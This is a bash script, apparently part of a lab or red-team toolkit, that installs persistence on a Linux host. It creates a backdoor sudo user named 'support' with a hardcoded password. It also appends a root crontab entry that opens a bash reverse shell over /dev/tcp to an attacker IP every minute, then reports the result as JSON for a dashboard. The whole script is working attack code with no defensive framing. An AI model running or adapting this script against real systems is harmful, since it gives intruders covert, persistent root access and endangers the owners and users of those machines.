#!/bin/bash
# Dynamic ATTACKER_IP from environment variable
ATTACKER_IP="${ATTACKER_IP:-192.168.1.10}"
PORT="4445"

echo "[*] Using ATTACKER_IP: $ATTACKER_IP"

echo "[*] Creating backdoor user..."
echo "$KALI_PASS" | sudo -S useradd -m -s /bin/bash -G sudo support 2>/dev/null
echo "$KALI_PASS" | sudo -S bash -c 'echo "support:SuperSecretPassword123" | chpasswd'

echo "[*] Adding cron job for reverse shell..."
CRON_CMD="* * * * * root bash -c 'bash -i >& /dev/tcp/$ATTACKER_IP/$PORT 0>&1'"
echo "$KALI_PASS" | sudo -S bash -c "echo '$CRON_CMD' >> /etc/crontab"

echo "[+] Persistence installed. Reverse shell to $ATTACKER_IP:$PORT"

# Output JSON for dashboard
python3 - "$ATTACKER_IP" "$PORT" << 'PYEOF'
import json, datetime, sys

attacker_ip, port = sys.argv[1], sys.argv[2]

result = {
    "script": "atk_persist_heavy.sh",
    "timestamp": datetime.datetime.now().isoformat(),
    "status": "success",
    "sections": {
        "persistence": {
            "backdoor_user": "support",
            "password": "SuperSecretPassword123",
            "reverse_shell": f"{attacker_ip}:{port}",
            "cron_job": "Added to /etc/crontab"
        }
    }
}

print(json.dumps(result))
PYEOF